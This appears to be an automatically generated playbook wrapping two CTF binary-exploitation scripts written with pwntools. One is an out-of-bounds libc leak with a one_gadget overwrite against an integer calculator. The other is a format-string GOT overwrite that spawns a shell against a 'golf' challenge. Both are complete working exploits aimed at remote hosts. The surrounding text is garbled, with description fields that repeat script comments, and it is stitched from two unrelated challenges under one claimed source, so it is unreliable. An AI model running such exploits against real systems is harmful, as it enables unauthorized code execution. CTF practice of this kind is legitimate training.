# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E9941CEBEC618235`
> Repository: nobodyisnobody/write-ups
> Original path: idekCTF.2021/pwn/Arithmetic.Calculator/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/idekCTF.2021/pwn/Arithmetic.Calculator/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** IdekCTF.2021
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*-

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', filename]).decode().split(' ')]

exe = ELF('./integer_calc')
libc = ELF('./libc.so.6')

rop = ROP(exe)

host, port = "arithmetic-calculator.chal.idek.team", "1337"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process(exe.path)

def store(idx,val):
  p.sendlineafter('> ', '0')
  p.sendlineafter('index: ', str(idx))
  p.sendlineafter('value: ', str(val))

def add(idx1,idx2):
  p.sendlineafter('> ', '2')
  p.sendlineafter('index: ', str(idx1))
  p.sendlineafter('index: ', str(idx2))

add(0,-19)
p.recvuntil('result: ',drop=True)
libc.address = int(p.recvuntil('\n',drop=True),10) - libc.sym['printf']
print('libc base = '+hex(libc.address))

onegadgets = one_gadget('libc.so.6', libc.address)

store(-21, onegadgets[1])

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- change -l0 to -l1 for more gadgets

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'error'

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l0', filename]).decode().split(' ')]

exe = ELF('./golf_patched')
libc = ELF('./libc.so.6')

host, port = "golf.chal.imaginaryctf.org", "1337"

while(True):
  if args.REMOTE:
    p = remote(host,port)
  else:
    p = process(exe.path)
  payload = '%*9$p%8$hn'+'\x00'*6+p64(exe.got['exit'])+p64(0x10d0)
  p.sendline(payload)
  p.recvuntil('0',drop=True)
  leak = int('0'+p.recv(13),16) 
  libc.address = leak - (0x00000000001ec980 + 131)

  low1 = libc.address & 0xffffffff
  if (((low1&0xff000000)>>24) > 0x05):
    p.close()
    print('.')
    continue
  print('leak = '+hex(leak))
  print('libc base = '+hex(libc.address))
  onegadgets = one_gadget('libc.so.6', libc.address)

  low1 = onegadgets[1] & 0xffffffff
  payload = '%*9$p%8$nX'+'\x00'*6+p64(exe.got['printf'])+p64(low1)

  p.sendline(payload)
  p.recvuntil('X',drop=True)
  print('got shell !')
  p.interactive()

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `idekCTF.2021/pwn/Arithmetic.Calculator/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/idekCTF.2021/pwn/Arithmetic.Calculator/working.exploit.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/imaginary.CTF.2022/pwn/golf/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
